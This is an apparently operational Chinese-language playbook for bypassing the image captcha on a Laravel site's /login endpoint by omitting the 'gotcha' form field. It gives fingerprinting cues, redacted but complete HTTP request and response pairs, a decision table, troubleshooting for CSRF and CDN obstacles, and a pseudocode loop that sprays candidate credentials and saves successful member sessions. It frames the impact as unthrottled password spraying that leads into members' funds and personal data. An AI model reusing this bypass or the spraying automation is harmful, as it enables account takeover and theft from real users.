# Laravel 会员登录 /login 图形验证码空值绕过（gotcha 省略即跳过）

## 1. 适用指纹
- Laravel 会话：`Set-Cookie: e8_SESSION=...; httponly`（或 `<APP>_SESSION`），`XSRF-TOKEN=...; samesite=lax`
- CSRF 双提交：请求头 `X-XSRF-TOKEN` = cookie 值 urldecode 后的完整值（可能是加密 JSON 串，原样放即可）
- 登录体字段：`username` / `password` / `gotcha`（图形码；另有 `name` = 绑定姓名）
- 图形码接口：`GET /api/member/captcha`（4 位图形码）；登录面**不使用** Cloudflare Turnstile
- 失败文案（统一，防枚举）：`{"status":"fail","messages":"登入失败，请重试"}`
- 验证码缺失兜底文案：`{"messages":"请输入验证码","errors":"captcha"}`
- 注册面（严格，Turnstile）：`{"status":"fail","messages":"验证码错误，请联系客服。","errors":"gotcha"}`

## 2. 原始证据链（脱敏）

### 2.1 取会话（必须带 Referer，否则只有 JS 跳转壳）
```http
GET /home HTTP/2
Host: www.<target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36
Accept: text/html,application/xhtml+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
Referer: https://www.<target>/
```
```
HTTP/2 200
set-cookie: XSRF-TOKEN=<REDACTED>; path=/; samesite=lax
set-cookie: e8_SESSION=<REDACTED>; path=/; httponly; samesite=lax
```

### 2.2 对照 A：提交空 gotcha → 卡在验证码
```http
POST /login HTTP/2
Host: www.<target>
Cookie: XSRF-TOKEN=<REDACTED>; e8_SESSION=<REDACTED>
X-XSRF-TOKEN: <XSRF-TOKEN cookie urldecode 后的完整值>
Referer: https://www.<target>/home
Origin: https://www.<target>
Content-Type: application/x-www-form-urlencoded

username=qatest&password=qapass&gotcha=
```
```json
{"messages":"请输入验证码","errors":"captcha"}
```

### 2.3 对照 B：删掉 gotcha 与 name → 直接进入凭据校验
```http
POST /login HTTP/2
Host: www.<target>
Cookie: XSRF-TOKEN=<REDACTED>; e8_SESSION=<REDACTED>
X-XSRF-TOKEN: <XSRF-TOKEN cookie urldecode 后的完整值>
Referer: https://www.<target>/home
Origin: https://www.<target>
Content-Type: application/x-www-form-urlencoded

username=qatest&password=qapass
```
```json
{"status":"fail","messages":"登入失败，请重试"}
```

### 2.4 对照 C：注册面 Turnstile 严格
```http
POST /register HTTP/2
Host: www.<target>
Cookie: <同上>
X-XSRF-TOKEN: <同上>
Content-Type: application/x-www-form-urlencoded

username=<random>&password=Abc123456&password_confirmation=Abc123456&secure_pin=123456&gotcha=&platform=web
```
```json
{"status":"fail","messages":"验证码错误，请联系客服。","errors":"gotcha"}
```

## 3. 判定表
| 请求 | 期望回显 | 含义 |
|---|---|---|
| 空 gotcha | `errors":"captcha"` / 请输入验证码 | 验证码分支确实存在 |
| 无 gotcha 键 | `登入失败，请重试` | **已进入凭据比对 → 绕过成立** |
| 无 gotcha + 正确口令 | status ok / 302 / 会员中心 | 喷洒命中 |
| 注册面任意 gotcha | `验证码错误，请联系客服。` | Turnstile 仅注册面 |

## 4. 自动化喷洒骨架（伪代码）
```python
# 1) 取会话
r = GET(BASE + "/home", headers={"Referer": BASE + "/", "User-Agent": UA})
sess_cookie = r.cookies                       # XSRF-TOKEN + e8_SESSION
xsrf = urllib.parse.unquote(sess_cookie["XSRF-TOKEN"])

# 2) 对每个候选口令：**不带 gotcha、不带 name**
for user, pwd in candidates:
    r = POST(BASE + "/login",
             headers={"X-XSRF-TOKEN": xsrf, "Referer": BASE + "/home",
                      "Origin": BASE, "User-Agent": UA,
                      "Content-Type": "application/x-www-form-urlencoded"},
             data={"username": user, "password": pwd},
             cookies={"XSRF-TOKEN": sess_cookie["XSRF-TOKEN"],
                      "e8_SESSION": sess_cookie["e8_SESSION"]})
    body = r.text
    if "登入失败，请重试" in body:   # 口令错，继续
        continue
    if "captcha" in body:            # 验证码分支被命中 → 参数写错了
        raise SystemExit("gotcha 键被带上了，检查 body")
    save_hit(user, pwd, body, r.cookies)   # 命中
    break
    # 每 N 次检查会话是否失效（遇 419 重新 GET /home）
```

## 5. 失败排查
- **419 Page Expired / CSRF token mismatch**：X-XSRF-TOKEN 缺失、用错了值（未 urldecode / 重新取会话后未替换）。
- **109~200 字节 JS 跳转壳**：缺 Referer，有的还要 UA / Accept-Language。
- **始终「请输入验证码」**：body 里存在 `gotcha=`（空值也算），删掉整个键。
- **CDN 静态 403 / 挑战页**：先打健康端点（如 `/api/news`）对比体积与响应头（`cf-cache-status: DYNAMIC`、`x-ratelimit-limit`），确认是应用响应再下结论。
- **修复态**：若后端把 gotcha 改成 required 语义，删字段会返回 `errors.captcha` 而非进入凭据比对 → 路线作废。

## 6. 影响
登录面唯一人机前置失效 → 无验证码、无失败次数提示的在线口令喷洒；命中即获得会员会话，进入资金/资料面。